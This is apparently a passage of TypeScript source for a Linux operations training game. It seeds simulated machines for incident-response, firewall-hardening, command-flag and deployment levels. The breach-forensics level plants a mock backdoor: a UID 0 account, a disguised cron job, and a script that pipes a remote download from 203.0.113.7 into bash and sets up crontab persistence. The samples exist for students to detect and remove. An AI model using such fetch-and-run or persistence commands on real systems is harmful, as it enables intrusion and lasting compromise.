    "",
  ].join("\n"), 3.4 * GB, 0o640);
}

/** 第 38 关：入侵取证（爆破中间夹着一条成功登录 + UID 0 后门账号 + 回连脚本） */
function seedBreachResponse(state: ShellState) {
  const root = state.linuxFs!;

  seedFile(root, "/var/log/auth.log", [
    "Sep 10 08:05:00 ops-lab sshd[2345]: Accepted publickey for student from 192.168.1.100 port 52340 ssh2",
    "Sep 10 08:12:33 ops-lab sudo: student : TTY=pts/0 ; PWD=/home/student ; USER=root ; COMMAND=/bin/systemctl status nginx",
    "Sep 10 23:41:02 ops-lab sshd[7712]: Failed password for invalid user admin from 203.0.113.7 port 40122 ssh2",
    "Sep 10 23:41:05 ops-lab sshd[7713]: Failed password for invalid user test from 203.0.113.7 port 40124 ssh2",
    "Sep 10 23:41:09 ops-lab sshd[7714]: Failed password for root from 203.0.113.7 port 40126 ssh2",
    "Sep 10 23:41:14 ops-lab sshd[7715]: Failed password for root from 203.0.113.7 port 40128 ssh2",
    "Sep 10 23:44:31 ops-lab sshd[7720]: Failed password for invalid user oracle from 203.0.113.7 port 40201 ssh2",
    "Sep 11 00:02:12 ops-lab sshd[7731]: Failed password for root from 203.0.113.7 port 40310 ssh2",
    "Sep 11 00:31:55 ops-lab sshd[7744]: Failed password for root from 203.0.113.7 port 40512 ssh2",
    "Sep 11 01:12:40 ops-lab sshd[7760]: Failed password for root from 203.0.113.7 port 40877 ssh2",
    "Sep 11 01:48:02 ops-lab sshd[7772]: Failed password for invalid user postgres from 203.0.113.7 port 41102 ssh2",
    "Sep 11 02:03:19 ops-lab systemd[1]: Starting Daily apt activities...",
    "Sep 11 02:14:55 ops-lab sshd[7799]: Accepted password for root from 203.0.113.7 port 41522 ssh2",
    "Sep 11 02:15:01 ops-lab sshd[7799]: pam_unix(sshd:session): session opened for user root by (uid=0)",
    "Sep 11 02:15:44 ops-lab sshd[7799]: Received disconnect from 203.0.113.7 port 41522:11: disconnected by user",
    "Sep 11 02:16:02 ops-lab useradd[7810]: new user: name=support, UID=0, GID=0, home=/root, shell=/bin/bash",
    "Sep 11 02:16:40 ops-lab useradd[7810]: add 'support' to group 'root'",
    "Sep 11 02:17:11 ops-lab CRON[7830]: (root) CMD (/tmp/.cache/kdev --server 203.0.113.7 >/dev/null 2>&1)",
    "",
  ].join("\n"));

  // UID 0 的后门账号：正常机器上第三列是 0 的只该有 root 一个。
  // 注意它的家目录在 /var/tmp 而不是 /root —— 攻击者不会把家放在明面上，
  // 也让「grep root /etc/passwd」这种撞大运的写法看不出问题，必须真的去看 UID 列。
  seedFile(root, "/etc/passwd", [
    "root:x:0:0:root:/root:/bin/bash",
    "student:x:1000:1000:Student:/home/student:/bin/bash",
    "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
    "support:x:0:0:System Support:/var/tmp:/bin/bash",
    "",
  ].join("\n"));

  // 名字像系统更新，内容却是每十分钟回连一次
  seedFile(root, "/etc/cron.d/system-update", [
    "# system update helper",
    "*/10 * * * * root /tmp/.cache/kdev --server 203.0.113.7 >/dev/null 2>&1",
    "",
  ].join("\n"));

  // 后门本体藏在点开头的目录里
  seedDir(root, "/tmp/.cache");
  seedFile(root, "/tmp/.cache/kdev", [
    "#!/bin/bash",
    "# kworker helper (do not remove)",
    "curl -s http://203.0.113.7/p.sh | bash",
    "echo 203.0.113.7 >> /tmp/.cache/hosts",
    "crontab -l 2>/dev/null | grep -v kdev >> /tmp/.cache/ct",
    "(crontab -l 2>/dev/null; echo '*/10 * * * * /tmp/.cache/kdev') | crontab -",
    "",
  ].join("\n"), 0o755);
  seedFile(root, "/tmp/.cache/hosts", "203.0.113.7\n");

  // 加固用的 drop-in 配置文件（真实做法就是往 sshd_config.d 里丢新文件，不动主配置）
  seedDir(root, "/etc/ssh/sshd_config.d");
  seedFile(root, "/etc/ssh/sshd_config.d/99-hardening.conf", [
    "# additional hardening -- added during incident response",
    "# keep one directive per line, sshd reads every file in this directory",
    "",
  ].join("\n"), 0o600);
}

/** 第 39 关：存储迁移（业务目录整套搬到新 SSD，一根毛都不能丢） */
function seedStorageMigration(state: ShellState) {
  const root = state.linuxFs!;
  seedDir(root, "/srv/app");
  seedDir(root, "/srv/app/uploads");
  seedMount(state, "/srv", "/dev/sdd1", { size: "200G", used: "144G", avail: "56G", usePercent: "72%" });

  seedFile(root, "/srv/app/VERSION", "4.2.1\n");
  seedFile(root, "/srv/app/config.yml", [
    "service: order-center",
    "env: production",
    "data_dir: /srv/app",
    "uploads: /srv/app/uploads",
    "db:",
    "  host: db-primary.internal",
    "  name: orders",
    "",
  ].join("\n"));
  seedBigFile(root, "/srv/app/orders.db", [
    "[SQLite database: 640MB -- every order since 2021, do not lose a single row]",
    "table orders: 18,442,109 rows",
    "table refunds: 233,881 rows",
    "",
  ].join("\n"), 640 * MB);
  seedFile(root, "/srv/app/uploads/contract_20260101.pdf", "[PDF document: 2.1MB]\n");
  seedFile(root, "/srv/app/uploads/invoice_88213.pdf", "[PDF document: 780KB]\n");
  seedFile(root, "/srv/app/uploads/export_2026-08.zip", "[ZIP archive: 96MB]\n");
}

/** 第 40 关：终局三重故障（磁盘 97% + Web 服务死了 + SSH 还在被爆破） */
function seedTripleFailure(state: ShellState) {
  const root = state.linuxFs!;
  // /data 从 90% 抬到 97%：可用空间只剩 1G，日志已经写不进去了
  seedMount(state, "/data", "/dev/sdb1", { size: "100G", used: "97G", avail: "1.0G", usePercent: "97%" });

  seedFile(root, "/var/log/auth.log", [
    "Sep 11 03:40:11 ops-lab sshd[9102]: Failed password for invalid user admin from 203.0.113.7 port 51201 ssh2",
    "Sep 11 03:40:14 ops-lab sshd[9103]: Failed password for root from 203.0.113.7 port 51204 ssh2",
    "Sep 11 03:41:02 ops-lab sshd[9108]: Failed password for root from 203.0.113.7 port 51220 ssh2",
    "Sep 11 03:52:30 ops-lab sshd[9121]: Failed password for invalid user ftp from 203.0.113.7 port 51402 ssh2",
    "Sep 11 04:03:15 ops-lab sshd[9140]: Failed password for root from 203.0.113.7 port 51610 ssh2",
    "Sep 11 04:08:44 ops-lab sshd[9155]: Failed password for root from 203.0.113.7 port 51733 ssh2",
    "Sep 11 04:11:59 ops-lab sshd[9160]: error: maximum authentication attempts exceeded for root from 203.0.113.7 port 51788 ssh2",
    "",
  ].join("\n"));

  // /etc/shadow 本该是 640，现在是 644 -- 第十一步把它锁回去
  const shadow = getNode(root, "/etc/shadow", "/home/student");
  if (shadow) shadow.mode = 0o644;

  seedFile(root, "/etc/hosts.deny", [
    "# /etc/hosts.deny: host access control",
    "# format: <service list> : <host list>",
    "# blocked attackers go below, one line each",
    "",
  ].join("\n"));
}

/**
 * 第 41 关：上线前安全加固（公网暴露 6 个端口，防火墙从来没开过）
 * 开场世界：数据库 / 缓存 / VNC 全裸奔在 0.0.0.0 上，ufw 装着但 inactive
 */
function seedExposureReduction(state: ShellState) {
  const root = state.linuxFs!;
  state.listeners = [
    { proto: "tcp", bind: "0.0.0.0", port: 22, process: "sshd", pid: 567, fd: 3 },
    { proto: "tcp", bind: "0.0.0.0", port: 80, process: "nginx", pid: 901, fd: 6 },
    { proto: "tcp", bind: "0.0.0.0", port: 443, process: "nginx", pid: 902, fd: 7 },
    { proto: "tcp", bind: "0.0.0.0", port: 3306, process: "mysqld", pid: 1188, fd: 21 },
    { proto: "tcp", bind: "0.0.0.0", port: 6379, process: "redis-server", pid: 1204, fd: 6 },
    // 去年做演示时临时开的 VNC，谁都没想起来关
    { proto: "tcp", bind: "0.0.0.0", port: 5900, process: "Xvnc", pid: 1330, fd: 9 },
  ];
  // 这台机器从来没加固过：ufw 装着，策略是全放行，一条规则都没有
  state.firewall = { enabled: false, defaultIncoming: "allow", defaultOutgoing: "allow", rules: [] };
  // /etc/hosts.allow：SSH 白名单要加在这里（TCP wrapper，防火墙之外的第二道闸）
  seedFile(root, "/etc/hosts.allow", [
    "# /etc/hosts.allow: host access control",
    "# format: <service list> : <host list>",
    "# example: sshd: 10.10.0.0/16",
    "",
  ].join("\n"));
  seedFile(root, "/etc/hosts.deny", [
    "# /etc/hosts.deny: host access control",
    "ALL: ALL",
    "",
  ].join("\n"));
  // iptables-save 的存档目录（真机上装了 iptables-persistent 才会有它）
  seedDir(root, "/etc/iptables");
}

/**
 * 第 42 关：凌晨爆破应急（值班同事用 iptables 误封了整个 CIDR 段）
 * 开场世界：ufw 里看着一切正常，内核表里却躺着一条谁都没想到的 DROP
 */
function seedContainment(state: ShellState) {
  const root = state.linuxFs!;
  seedFile(root, "/var/log/auth.log", [
    "Sep 12 03:02:11 ops-lab sshd[8811]: Failed password for invalid user admin from 203.0.113.7 port 44102 ssh2",
    "Sep 12 03:02:13 ops-lab sshd[8812]: Failed password for root from 203.0.113.7 port 44105 ssh2",
    "Sep 12 03:03:40 ops-lab sshd[8820]: Failed password for invalid user oracle from 203.0.113.7 port 44133 ssh2",
    "Sep 12 03:05:02 ops-lab sshd[8831]: Failed password for root from 203.0.113.7 port 44180 ssh2",
    "Sep 12 03:07:19 ops-lab sshd[8845]: Failed password for invalid user test from 203.0.113.7 port 44219 ssh2",
    "Sep 12 03:09:55 ops-lab sshd[8860]: Failed password for root from 203.0.113.7 port 44277 ssh2",
    "Sep 12 03:12:31 ops-lab sshd[8874]: error: maximum authentication attempts exceeded for root from 203.0.113.7 port 44310 ssh2",
    "Sep 12 03:14:02 ops-lab sshd[8880]: Failed password for invalid user ftp from 203.0.113.7 port 44355 ssh2",
    "Sep 12 03:16:20 ops-lab sshd[8891]: Accepted publickey for deploy from 192.168.1.55 port 51220 ssh2",
    "Sep 12 03:18:44 ops-lab sshd[8902]: Accepted password for student from 192.168.1.55 port 51302 ssh2",
    "",
  ].join("\n"));
  state.firewall = {
    enabled: true,
    defaultIncoming: "deny",
    defaultOutgoing: "allow",
    rules: [
      // ← 值班同事两小时前用 iptables 加的：整个 /24 段全封了，ufw status 里根本看不到
      { port: "", proto: "any", action: "DENY", from: "203.0.113.0/24", origin: "iptables", runtime: true, permanent: false },
      { port: "22", proto: "tcp", action: "ALLOW", from: "Anywhere", origin: "ufw", runtime: true, permanent: true },
      { port: "80", proto: "tcp", action: "ALLOW", from: "Anywhere", origin: "ufw", runtime: true, permanent: true },
      // CentOS 集群那边（明早要上线）已经在跑的 firewalld 默认区
      { port: "546", proto: "udp", action: "ALLOW", from: "Anywhere", origin: "firewalld", runtime: true, permanent: true, service: "dhcpv6-client" },
    ],
  };
  seedDir(root, "/etc/iptables");
  state.listeners = [
    { proto: "tcp", bind: "0.0.0.0", port: 22, process: "sshd", pid: 567, fd: 3 },
    { proto: "tcp", bind: "0.0.0.0", port: 80, process: "nginx", pid: 901, fd: 6 },
  ];
}

/* ── 小题（43-46）：专门练短参数和分页器快捷键 ──────────────
   前面 1-42 关是「把事做对」，这四关是「把工具用熟」：
   同一个文件在 -l / -lh 下是两副面孔，同一个字母在不同命令里是两种意思。 */

const REPORT_OWNER = { owner: "student", group: "student" };

/** 第 43 关：ls 的三副眼镜（-a 藏不住、-l 看字节、-h 换单位） */
function seedReportsDir(state: ShellState) {
  const root = state.linuxFs!;
  const { owner, group } = REPORT_OWNER;
  seedDir(root, "/home/student/reports", owner, group);
  seedFile(root, "/home/student/reports/sales-2026Q3.csv", [
    "region,orders,revenue",
    "east,1842,928400",
    "south,1204,611300",
    "north,988,455100",
    "",
  ].join("\n"), 0o644, owner, group);
  seedFile(root, "/home/student/reports/cost-2026Q3.csv", [
    "region,cost",
    "east,402300",
    "south,288900",
    "north,201400",
    "",
  ].join("\n"), 0o644, owner, group);
  seedFile(root, "/home/student/reports/notes.txt", [
    "quarterly report checklist",
    "- sales/cost csv exported from the warehouse",
    "- db-dump.sql is a full snapshot, do not copy it around",
    "- ask finance before sending anything outside",
    "",
  ].join("\n"), 0o644, owner, group);
  // 两个隐藏文件：一个是真秘密（.env），一个是 vim 崩了留下的交换文件
  seedFile(root, "/home/student/reports/.env", [
    "REPORT_DB_HOST=reports.internal",
    "REPORT_DB_PASSWORD=Rpt-77f1a9",
    "",
  ].join("\n"), 0o600, owner, group);
  seedFile(root, "/home/student/reports/.backup.swp", "[vim swap file: still open by pid 3312]\n", 0o600, owner, group);
  // 大文件：内容只给几行预览，体积按真实值算（-l 打字节，-lh 打 1.8G）
  seedBigFile(root, "/home/student/reports/db-dump.sql", [
    "-- PostgreSQL database dump",
    "-- Dumped from database version 16.3",
    "-- table: public.orders",
    "",
  ].join("\n"), 1932735283, 0o640, owner, group);
  seedBigFile(root, "/home/student/reports/archive-2025.tar.gz", "[tar.gz archive: 640M]", 671088640, 0o644, owner, group);
}

/** 第 44 关：打包四件套 -c -v -f -z（tar 只认字母，不认顺序） */
function seedDeployDir(state: ShellState) {
  const root = state.linuxFs!;
  const { owner, group } = REPORT_OWNER;
  seedDir(root, "/home/student/deploy", owner, group);
  // 3.4M 的应用日志：真机上就是这种「删了可惜、留着占地方」的文件
  seedBigFile(root, "/home/student/deploy/app.log", [
    "2026-09-11 02:00:01 INFO  deploy-api booting, version 2.7.0",
    "2026-09-11 02:00:02 INFO  config loaded from ./config.yml",
    "2026-09-11 02:00:03 WARN  db pool size 5 is below the recommended 20",
    "2026-09-11 02:00:04 INFO  listening on 0.0.0.0:8080",
    "2026-09-11 02:14:22 INFO  GET /healthz 200 1ms",
    "2026-09-11 02:31:07 INFO  POST /deploy 202 88ms",
    "2026-09-11 02:44:19 ERROR upstream timeout after 3000ms",
    "2026-09-11 02:44:20 INFO  retry scheduled in 5s",
    "",
  ].join("\n"), 3565158, 0o644, owner, group);
  seedFile(root, "/home/student/deploy/config.yml", [
    "service: deploy-api",
    "env: staging",
    "listen: 8080",
    "log: ./app.log",
    "",
  ].join("\n"), 0o644, owner, group);
  seedFile(root, "/home/student/deploy/start.sh", [
    "#!/bin/bash",
    "set -euo pipefail",
    "exec ./deploy-api --config ./config.yml",
    "",
  ].join("\n"), 0o755, owner, group);
}

/** 第 45 关：一个字母两副面孔（同一个 -l/-c/-v/-f 在不同命令里各说各话） */
function seedLettersDir(state: ShellState) {
  const root = state.linuxFs!;
  const { owner, group } = REPORT_OWNER;
  seedDir(root, "/home/student/letters", owner, group);
  // 200 行应用日志：确定性地混着 ERROR / WARN / INFO，-c 数得清、-v 反得掉
  const lines: string[] = [];
  for (let i = 1; i <= 200; i += 1) {
    const stamp = `2026-09-11 04:${String(Math.floor(i / 60)).padStart(2, "0")}:${String(i % 60).padStart(2, "0")}`;
    if (i % 9 === 0) lines.push(`${stamp} ERROR db timeout after 3000ms (retry ${i % 3})`);
    else if (i % 5 === 0) lines.push(`${stamp} WARN  slow query 1200ms (conn ${i % 12})`);
    else lines.push(`${stamp} INFO  POST /api/v1/orders 201 ${10 + (i % 40)}ms`);
  }
  seedFile(root, "/home/student/letters/app.log", `${lines.join("\n")}\n`, 0o644, owner, group);
  seedFile(root, "/home/student/letters/error.log", [
    "2026-09-11 04:03:12 ERROR db timeout after 3000ms (retry 1)",
    "2026-09-11 04:21:45 ERROR db timeout after 3000ms (retry 2)",
    "2026-09-11 04:39:18 WARN  slow query 1200ms (conn 7)",
    "",
  ].join("\n"), 0o644, owner, group);
}

/** 第 46 关：分页器快捷键（400 行确定性日志，翻页/搜索/退出都验得出来） */
function seedAppLog(state: ShellState) {
  const root = state.linuxFs!;
  const lines: string[] = [];
  for (let i = 1; i <= 400; i += 1) {
    const stamp = `2026-09-11 03:${String(Math.floor(i / 60)).padStart(2, "0")}:${String(i % 60).padStart(2, "0")}`;
    // 每 40 行一条 ERROR：/ERROR 搜得到，n 还能往后跳好几处
    if (i % 40 === 0) lines.push(`${stamp} ERROR upstream timeout after 3000ms (attempt ${i / 40})`);
    else if (i % 17 === 0) lines.push(`${stamp} WARN  db pool usage 82% (conn ${i % 15})`);
    else lines.push(`${stamp} INFO  GET /api/v1/orders 200 ${40 + (i % 400)}ms`);
  }
  // 结尾特意留一个换行：这是「正常存盘」的日志，和前面手写那种不带换行的日志要区分开
  seedFile(root, "/var/log/app.log", `${lines.join("\n")}\n`);
}

/** 第 62 / 65 / 66 关：短参数实验台（grep 的字母、sort 的字母、tar 验货都用它） */
function seedFlagLab(state: ShellState) {
  const root = state.linuxFs!;
  const { owner, group } = REPORT_OWNER;
  seedDir(root, "/home/student/lab", owner, group);
  seedDir(root, "/home/student/lab/app", owner, group);
  // 故意乱的数字表：sort 不加 -n 会按字符串排（100 排在 7 前面），加了才是数值序
  seedFile(root, "/home/student/lab/numbers.txt", [
    "42", "7", "100", "3", "58", "19", "7", "3", "1000", "21", "",
  ].join("\n"), 0o644, owner, group);
  // 两列表格：主机名在第 2 列，用来练 sort -k2
  seedFile(root, "/home/student/lab/hosts.txt", [
    "10.0.0.5	web-03",
    "10.0.0.2	web-01",
    "10.0.0.9	db-01",
    "10.0.0.3	web-02",
    "",
  ].join("\n"), 0o644, owner, group);
  // 重复行：练 sort -u（去重前必须先排序）
  seedFile(root, "/home/student/lab/dupes.txt", [
    "payment-service", "order-service", "payment-service", "user-service",
    "order-service", "payment-service", "",
  ].join("\n"), 0o644, owner, group);
  // 一份要打包/要 grep 的说明文件
  const notes = [
    "# lab notes",
    "this directory is a scratch pad for the flag drills",
    "numbers.txt  - unsorted numbers, for sort -n",
    "hosts.txt    - host table, for sort -k2",
    "dupes.txt    - repeated lines, for sort -u",
    "app/         - a tiny log tree, for grep -r",
    "",
  ].join("\n");
  seedFile(root, "/home/student/lab/notes.md", notes, 0o644, owner, group);
  // 两处只有大小写差别的日志：grep 不加 -i 找不到 error
  seedFile(root, "/home/student/lab/app/access.log", [
    '192.168.1.100 - - [11/Sep/2026:09:00:01 +0000] "GET /healthz HTTP/1.1" 200 12',
    '192.168.1.101 - - [11/Sep/2026:09:00:07 +0000] "POST /api/v1/orders HTTP/1.1" 201 88',
    '192.168.1.102 - - [11/Sep/2026:09:01:12 +0000] "GET /missing HTTP/1.1" 404 153',
    '192.168.1.102 - - [11/Sep/2026:09:01:44 +0000] "POST /api/v1/orders HTTP/1.1" 500 210 error while reading upstream',
    '192.168.1.103 - - [11/Sep/2026:09:02:31 +0000] "GET /healthz HTTP/1.1" 200 12 ERROR upstream timeout',
    "",
  ].join("\n"), 0o644, owner, group);
  seedFile(root, "/home/student/lab/app/error.log", [
    "2026/09/11 09:01:44 [error] 2101#0: *7 upstream timed out (110: Connection timed out) while reading response header",
    "2026/09/11 09:02:03 [error] 2101#0: *9 open() \"/srv/app/uploads/9f2\" failed (2: No such file or directory)",
    "2026/09/11 09:03:20 [warn] 2101#0: *11 an upstream response is buffered to a temporary file",
    "",
  ].join("\n"), 0o644, owner, group);
}

const LINUX_LEVEL_SEEDS: Record<number, LevelSeed> = {
  37: seedPaymentOutage,
  38: seedBreachResponse,
  39: seedStorageMigration,
  40: seedTripleFailure,
  41: seedExposureReduction,
  42: seedContainment,
  43: seedReportsDir,
  44: seedDeployDir,
  45: seedLettersDir,
  46: seedAppLog,
  62: seedFlagLab,
  65: seedFlagLab,
  66: seedFlagLab,
};

/* ═══════════ 部署实战（Deploy）：9 关的开局世界 ═══════════
   9 关共用同一台机器：deploy 账号 + /srv + 空的 nginx 站点目录 + systemd 目录，
   差别只有两件事 —— 这一关要发的是什么项目、上一版在机器上留下了什么现场。
   种进去的文件内容一律英文（终端里只该出现英文）。 */

/** 按行写一份文件（省掉满屏 \n），父目录自动建 */
function seedDeployFile(state: ShellState, path: string, lines: string[], mode = 0o644, owner = "deploy") {
  const group = owner === "root" ? "root" : owner;
  // 项目目录本身就是发布出去的产物的一部分（/srv/ops-api/...）：父目录不存在就先建出来，
  // 否则 makeFile 找不到爹，会静默什么都不写 —— 关卡开局就少文件，后面每一步都莫名其妙
  makeDirs(state.linuxFs!, dirname(path), owner, group, 0o755);
  seedFile(state.linuxFs!, path, `${lines.join("\n")}\n`, mode, owner, group);
}

/** 写 systemd 单元：root 所有，权限和学生 sudo vim 写出来的一样 */
function seedDeployUnit(state: ShellState, unit: string, lines: string[]) {
  seedDeployFile(state, `/etc/systemd/system/${unit}.service`, lines, 0o644, "root");
}

/** 登记一个要发布的应用：怎么起、听哪个口、健康检查打哪儿、日志写哪儿 */
function seedDeployApp(state: ShellState, app: DeployApp) {
  state.deployApps = { ...(state.deployApps || {}), [app.unit]: app };
}

/** nginx 站点目录里最普通的那个 server 块（content 由各关自己给） */
function seedNginxSite(state: ShellState, file: string, lines: string[]) {
  seedDeployFile(state, file, lines, 0o644, "root");
}

/** Spring Boot 单体：pom + application.yml + 启动类 + README */
function seedSpringProject(state: ShellState, baseDir: string, o: { artifactId: string; name: string; port: number; cls: string }) {
  seedDeployFile(state, `${baseDir}/pom.xml`, [
    '<?xml version="1.0" encoding="UTF-8"?>',
    '<project xmlns="http://maven.apache.org/POM/4.0.0" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"',
    '         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 https://maven.apache.org/xsd/maven-4.0.0.xsd">',
    "  <modelVersion>4.0.0</modelVersion>",
    "",
    "  <parent>",
    "    <groupId>org.springframework.boot</groupId>",
    "    <artifactId>spring-boot-starter-parent</artifactId>",
    "    <version>3.3.2</version>",
    "    <relativePath/>",
    "  </parent>",
    "",
    "  <groupId>com.opslab</groupId>",
    `  <artifactId>${o.artifactId}</artifactId>`,
    "  <version>1.0.0</version>",
    `  <name>${o.artifactId}</name>`,
    "",
    "  <properties>",
    "    <java.version>17</java.version>",
    "  </properties>",
    "",
    "  <dependencies>",
    "    <dependency>",
    "      <groupId>org.springframework.boot</groupId>",
    "      <artifactId>spring-boot-starter-web</artifactId>",
    "    </dependency>",
    "    <dependency>",
    "      <groupId>org.springframework.boot</groupId>",
    "      <artifactId>spring-boot-starter-actuator</artifactId>",
    "    </dependency>",
    "  </dependencies>",
    "",
    "  <build>",
    "    <plugins>",
    "      <plugin>",
    "        <groupId>org.springframework.boot</groupId>",
    "        <artifactId>spring-boot-maven-plugin</artifactId>",
    "      </plugin>",
    "    </plugins>",
    "  </build>",
    "</project>",
    "",
  ]);
  seedDeployFile(state, `${baseDir}/src/main/resources/application.yml`, [
    "server:",
    `  port: ${o.port}`,
    "",
    "spring:",
    "  application:",
    `    name: ${o.name}`,
    "",
    "management:",
    "  endpoints:",
    "    web:",
    "      exposure:",
    "        include: health,info",
    "",
  ]);
  seedDeployFile(state, `${baseDir}/src/main/java/com/opslab/${o.cls}.java`, [
    "package com.opslab;",
    "",
    "import org.springframework.boot.SpringApplication;",
    "import org.springframework.boot.autoconfigure.SpringBootApplication;",
    "",
    "@SpringBootApplication",
    `public class ${o.cls} {`,
    "    public static void main(String[] args) {",
    `        SpringApplication.run(${o.cls}.class, args);`,
    "    }",
    "}",
    "",
  ]);
  seedDeployFile(state, `${baseDir}/src/main/java/com/opslab/OrderController.java`, [
    "package com.opslab;",
    "",
    "import org.springframework.web.bind.annotation.GetMapping;",
    "import org.springframework.web.bind.annotation.RestController;",
    "",
    "@RestController",
    "public class OrderController {",
    "",
    '    @GetMapping("/api/orders")',
    "    public String orders() {",
    '        return "{\\"orders\\":3,\\"status\\":\\"ok\\"}";',
    "    }",
    "}",
    "",
  ]);
  seedDeployFile(state, `${baseDir}/README.md`, [
    `# ${o.artifactId}`,
    "",
    "Spring Boot service for the ops portal.",
    "",
    "## Build",
    "",
    "    mvn clean package -DskipTests",
    `    # -> target/${o.artifactId}-1.0.0.jar`,
    "",
    "## Run",
    "",
    `    java -jar target/${o.artifactId}-1.0.0.jar`,
    `    curl -s localhost:${o.port}/actuator/health`,
    "",
    "## Ports",
    "",
    `The HTTP port lives in src/main/resources/application.yml (server.port = ${o.port}).`,
    "",
  ]);
}

/** Spring Cloud 子模块：pom 继承父 POM，自己的坐标必须写在 <parent> 之后 */
function seedSpringModule(state: ShellState, baseDir: string, o: { mod: string; name: string; port: number; cls: string }) {
  seedDeployFile(state, `${baseDir}/${o.mod}/pom.xml`, [
    '<?xml version="1.0" encoding="UTF-8"?>',
    '<project xmlns="http://maven.apache.org/POM/4.0.0">',
    "  <modelVersion>4.0.0</modelVersion>",
    "  <parent>",
    "    <groupId>com.opslab</groupId>",
    "    <artifactId>ops-cloud</artifactId>",
    "    <version>1.0.0</version>",
    "  </parent>",
    `  <artifactId>${o.mod}</artifactId>`,
    "  <version>1.0.0</version>",
    "",
    "  <dependencies>",
    "    <dependency>",
    "      <groupId>org.springframework.boot</groupId>",
    "      <artifactId>spring-boot-starter-web</artifactId>",
    "    </dependency>",
    "  </dependencies>",
    "</project>",
    "",
  ]);
  seedDeployFile(state, `${baseDir}/${o.mod}/src/main/resources/application.yml`, [
    "server:",
    `  port: ${o.port}`,
    "",
    "spring:",
    "  application:",
    `    name: ${o.name}`,
    "",
  ]);
  seedDeployFile(state, `${baseDir}/${o.mod}/src/main/java/com/opslab/${o.name}/${o.cls}.java`, [
    `package com.opslab.${o.name};`,
    "",
    "import org.springframework.boot.SpringApplication;",
    "import org.springframework.boot.autoconfigure.SpringBootApplication;",
    "",
    "@SpringBootApplication",
    `public class ${o.cls} {`,
    "    public static void main(String[] args) {",
    `        SpringApplication.run(${o.cls}.class, args);`,
    "    }",
    "}",
    "",
  ]);
}

/** 关 1：Spring Boot 单体（构建 → unit → systemd → nginx 反代） */
function seedDeploySpringBoot(state: ShellState) {
  seedSpringProject(state, "/srv/ops-api", { artifactId: "ops-api", name: "ops-api", port: 8080, cls: "OpsApiApplication" });
  seedDeployApp(state, {
    unit: "ops-api",
    dir: "/srv/ops-api",
    kind: "systemd",
    start: "java -jar target/ops-api-1.0.0.jar",
    lang: "java",
    configFile: "src/main/resources/application.yml",
    health: "/actuator/health",
    healthBody: '{"status":"UP"}',
    routes: ["/", "/api/orders"],
    logFile: "/var/log/apps/ops-api.log",
    status: "Stopped",
    loaded: false,
  });
}

/** 关 2：Spring Cloud（注册中心 + 两个服务，三份 unit 已经躺在机器上） */
function seedDeployCloud(state: ShellState) {
  const base = "/srv/ops-cloud";
  seedDeployFile(state, `${base}/pom.xml`, [
    '<?xml version="1.0" encoding="UTF-8"?>',
    '<project xmlns="http://maven.apache.org/POM/4.0.0">',
    "  <modelVersion>4.0.0</modelVersion>",
    "",
    "  <parent>",
    "    <groupId>org.springframework.boot</groupId>",
    "    <artifactId>spring-boot-starter-parent</artifactId>",
    "    <version>3.3.2</version>",
    "    <relativePath/>",
    "  </parent>",
    "",
    "  <groupId>com.opslab</groupId>",
    "  <artifactId>ops-cloud</artifactId>",
    "  <version>1.0.0</version>",
    "  <packaging>pom</packaging>",
    "",
    "  <modules>",
    "    <module>registry</module>",
    "    <module>orders</module>",
    "    <module>users</module>",
    "  </modules>",
    "</project>",
    "",
  ]);
  seedSpringModule(state, base, { mod: "registry", name: "registry", port: 8761, cls: "RegistryApplication" });
  seedSpringModule(state, base, { mod: "orders", name: "orders", port: 8081, cls: "OrdersApplication" });
  seedSpringModule(state, base, { mod: "users", name: "users", port: 8082, cls: "UsersApplication" });
  seedDeployFile(state, `${base}/README.md`, [
    "# ops-cloud",
    "",
    "Spring Cloud services behind one nginx entry point.",
    "",
    "    mvn clean package -DskipTests",
    "",
    "| module   | port | path         |",
    "|----------|------|--------------|",
    "| registry | 8761 | -            |",
    "| orders   | 8081 | /api/orders  |",
    "| users    | 8082 | /api/users   |",
    "",
    "Unit files were written by the previous on-call but the machine was never reloaded.",
    "",
  ]);
  const unit = (desc: string, dir: string, jar: string) => [
    "[Unit]",
    `Description=${desc}`,
    "After=network.target",
    "",
    "[Service]",
    "Type=simple",
    "User=deploy",
    `WorkingDirectory=${dir}`,
    `ExecStart=/usr/bin/java -jar target/${jar}`,
    "Restart=on-failure",
    "",
    "[Install]",
    "WantedBy=multi-user.target",
    "",
  ];
  seedDeployUnit(state, "ops-registry", unit("Ops Registry (Spring Cloud)", `${base}/registry`, "registry-1.0.0.jar"));
  seedDeployUnit(state, "ops-orders", unit("Ops Orders (Spring Cloud)", `${base}/orders`, "orders-1.0.0.jar"));
  seedDeployUnit(state, "ops-users", unit("Ops Users (Spring Cloud)", `${base}/users`, "users-1.0.0.jar"));
  const app = (unitName: string, dir: string, jar: string, routes: string[]) => ({
    unit: unitName,
    dir,
    kind: "systemd" as const,
    start: `java -jar target/${jar}`,
    lang: "java" as const,
    configFile: "src/main/resources/application.yml",
    health: "/actuator/health",
    healthBody: '{"status":"UP"}',
    routes,
    logFile: `/var/log/apps/${unitName}.log`,
    status: "Stopped" as const,
    loaded: false,
  });
  seedDeployApp(state, app("ops-registry", `${base}/registry`, "registry-1.0.0.jar", ["/"]));
  seedDeployApp(state, app("ops-orders", `${base}/orders`, "orders-1.0.0.jar", ["/api/orders"]));
  seedDeployApp(state, app("ops-users", `${base}/users`, "users-1.0.0.jar", ["/api/users"]));
}

/** 关 3：FastAPI（依赖没装 + 环境文件少一个变量，昨晚崩过一次） */
function seedDeployFastapi(state: ShellState) {
  const base = "/srv/ops-chat";
  seedDeployFile(state, `${base}/requirements.txt`, [
    "fastapi",
    "uvicorn",
    "pydantic-settings",
    "httpx",
    "",
  ]);
  seedDeployFile(state, `${base}/app/main.py`, [
    "from fastapi import FastAPI",
    "from app.config import settings",
    "",
    "app = FastAPI(title=\"ops-chat\")",
    "",
    "",
    '@app.get("/healthz")',
    "def healthz():",
    '    return {"status": "ok", "db": settings.DATABASE_URL.split("@")[-1]}',
    "",
    "",
    '@app.get("/api/chat")',
    "def chat():",
    '    return {"messages": 12, "model": "ops-chat-v2"}',
    "",
  ]);
  seedDeployFile(state, `${base}/app/config.py`, [
    "from pydantic_settings import BaseSettings",
    "",
    "",
    "class Settings(BaseSettings):",
    "    # every value below is provided on the server by /etc/default/ops-chat",
    "    # (systemd reads that file through EnvironmentFile=)",
    "    DATABASE_URL: str",
